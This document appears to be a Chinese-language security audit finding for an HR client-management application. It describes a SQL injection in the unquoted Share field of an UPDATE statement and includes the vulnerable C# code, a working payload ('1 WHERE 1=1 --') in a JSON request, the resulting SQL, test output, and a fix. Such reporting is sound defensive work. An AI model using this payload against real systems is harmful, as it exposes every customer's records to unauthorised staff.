# M-31 `Client/Update` 的 `Data.Share` 位于数值位且不加引号 → 一键把全公司客户转公开

| 项 | 值 |
|---|---|
| **严重性** | High (CVSS 3.1 估算 8.1 — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N`) |
| **漏洞类型** | CWE-89 SQL 注入（数值上下文，`SET` 子句）/ CWE-639 越权修改 |
| **前置条件** | 任意已登录账号 |
| **影响** | 一次请求把**全公司所有客户**的 `Share` 置 1（公开），随后可完整读取所有客户档案 |
| **位置** | `src_HRTL_Client/HRTL_Client/Client.cs:516-527`（`Set_Update` 的属性反射循环） |
| **PCAP** | `pcap/M31-client-share-set-injection.pcapng`（10.9 KB） |
| **执行日志** | `pcap/M31-client-share-set-injection.log` |
| **重放脚本** | `probe_M31.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 漏洞代码

`Client.Set_Update`（`Client.cs:508`）用反射遍历请求体反序列化出的 `Obj_Client` 全部属性，逐个拼进 `SET` 子句。唯一的特殊处理是 `Share`：

```csharp
text = ((!(name == "Share"))
        ? (text + ",[" + name + "]='" + sc.DBstr(value.ToString()) + "'")     // 有引号
        : (text + ",[" + name + "]="  + sc.DBstr(value.ToString())));          // ← Share 无引号
```

之所以特殊处理，是因为 `HR_Client.Share` 是 `INTEGER` 列，其余 20 个 `Text*` 是 `TEXT`。

随后（`:526-527`）：

```csharp
text = text + " WHERE " + await Get_Where(hr_Data);
d.Add_Del_Update(text);
```

`Get_Where` 的片段（`:1056-1077`）是标准的 `[Del]=0 AND (...)` + `[ClientID] IN (...)`，**本身没有注入**。问题全在 `SET` 侧的 `Share` —— 值没加引号，`DBstr` 在数值位置零防护，所以 **`WHERE` 之前的语句体被改写**，应用的 `WHERE` 形同虚设。

## 2. 实测

```
[setup] C1 属 emp01 (Share=0)，C2 属 boss (Share=0)

对照（正常用法）：Data={"Search":{"ClientID":"C1","Share":"0"},"Data":{"Share":"1"}}
    [('C1','小李的客户','emp01', 1), ('C2','老板的机密客户','boss', 0)]
    ↑ 只有自己那条 C1 变 1，C2 不受影响 —— 应用正常行为

注入：Data={"Search":{"ClientID":"C1","Share":"0"},"Data":{"Share":"1 WHERE 1=1 --"}}
    [('C1','小李的客户','emp01', 1), ('C2','老板的机密客户','boss', 1)]
    ↑ C1 和 C2 同时变 1 —— WHERE 被 -- 注释掉，UPDATE 作用于全表
```

生成的实际 SQL：

```sql
UPDATE [HR_Client] SET [Del]=[Del],[Share]=1 WHERE 1=1 -- WHERE [Del]=0 AND (...) AND [ClientID] IN ('C1')
```

（`Share` 属性会被反射循环先追加到 `SET`，原 `WHERE` 被 `--` 吞掉。）

**后果**（同一脚本内已验证）：

```
emp01 可见客户: ['老板的机密客户', '小李的客户']
```

因为 `Get_Where`（`:1057`）对非 admin 的过滤条件是：

```csharp
where += " AND ([UserName]='" + me + "' COLLATE NOCASE OR [Share]=1)";
```

`Share=1` 意味着"对全公司公开"。所以本漏洞**不直接读数据，而是先把别人数据的可见性打开**，再用完全正常的 `Get_List` 去读——**整个读取过程在任何日志里都表现为合法查询**，比 H-2 的直接跨租户注入更隐蔽。

## 3. 危害

- **不可逆且无感知的权限扩散**：`Share` 是业务字段（"是否共享给同事"），管理员看到 `Share=1` 只会以为员工自愿共享，不会识别为攻击痕迹；
- **一次请求覆盖全公司**：不需要知道任何 `ClientID`，不需要枚举，`1 WHERE 1=1 --` 即可；
- **绕过 H-2 的正面检测**：H-2 是"查询里带注入特征"，本漏洞的注入发生在 `UPDATE` 的 `SET` 里，查询阶段干干净净；
- **横向放大**：客户档案含联系人、地址、合同金额、跟进记录，全部随 `Share=1` 对全员开放；
- **可与 H-13 叠加**：先 `Share=1` 公开，再 `Transfer` 批量划到自己名下——客户在所有者的角度也被真正夺走。

## 4. 为什么容易漏

- 审计 `Client.Set_Update` 时容易只盯着 `" WHERE " + await Get_Where(hr_Data)`，看到 `Get_Where` 里有 `[UserName]` 过滤就判为"有归属校验"，**忽略了 `SET` 侧的注入可以整段作废 `WHERE`**；
- `Share` 的代码分支是一个 `?:` 三元表达式，形式上像"类型适配"而非"安全处理"，读代码时容易被当作无关实现细节跳过；
- 已有 **M-12**（`ColName_Update` 无 WHERE 批量改 Share）覆盖了"Share 被批量改"的现象，容易误以为该风险已归档——但 M-12 是"代码里本来就没有 WHERE"，本条是"WHERE 被注入吃掉"，**修复方式完全不同**；
- 这个类已有 H-2 / H-13 / M-20 三条，容易产生"已充分覆盖"的错觉。

## 5. 修复

```csharp
// 1) 修正 SET 侧的数值列：必须强类型
switch (name)
{
    case "Share":
    case "Flag":                       // 也是数值列，同样不能加引号
        if (!int.TryParse(value.ToString(), out var n)) continue;    // 非法就跳过，不要拼
        text += ",[" + name + "]=" + n.ToString(CultureInfo.InvariantCulture);
        break;
    default:
        text += ",[" + name + "]='" + sc.DBstr(value.ToString()) + "'";
        break;
}
```

要点：

1. **凡是不加引号的列，值都必须先 `TryParse`**——这是判定"哪里需要强类型"的唯一标准，比查 schema 更可靠；
2. `Client.Insert` 的 `VALUES(...," + sc.DBstr(hr2.Share) + ",...)`（`Client.cs:390`）是**同一个缺陷的 INSERT 侧**，同样需要改；
3. `Obj_Client.Flag` 也是 `INTEGER`，虽然当前循环里未特判（会走带引号分支，SQLite 会隐式转换），但不宜依赖隐式转换；
4. **反射拼 `SET` 子句这个模式本身应废弃**——属性名直接成为列名、值直接成为字面量，任何未来新增的数值列都会重犯这个错。建议改为显式字段白名单 + 参数化。

## 6. 与已有条目的关系

| 条目 | 机制 | 修复 |
|---|---|---|
| **M-12** | `ColName_Update` 里 `UPDATE [HR_Client] SET [Share]=...` **根本没有 WHERE** | 加 WHERE |
| **M-31**（本条） | `Client/Update` 里 `SET [Share]=<注入>` **把 WHERE 注释掉** | SET 侧强类型 |
| **H-2** | 读侧 `Search.Share` 注入 | 参数化 |
| **H-13** | H-2 喂给 `Transfer` 的写侧 | 参数化 + 归属校验 |

四者都围绕 `Share` 字段，但**四个不同的代码位置、四种不同的修复**。只修其中一条，另外三条依然可用——这正是"按漏洞类型扫描"容易漏、必须"按 `case`/按字段位置扫描"的原因。
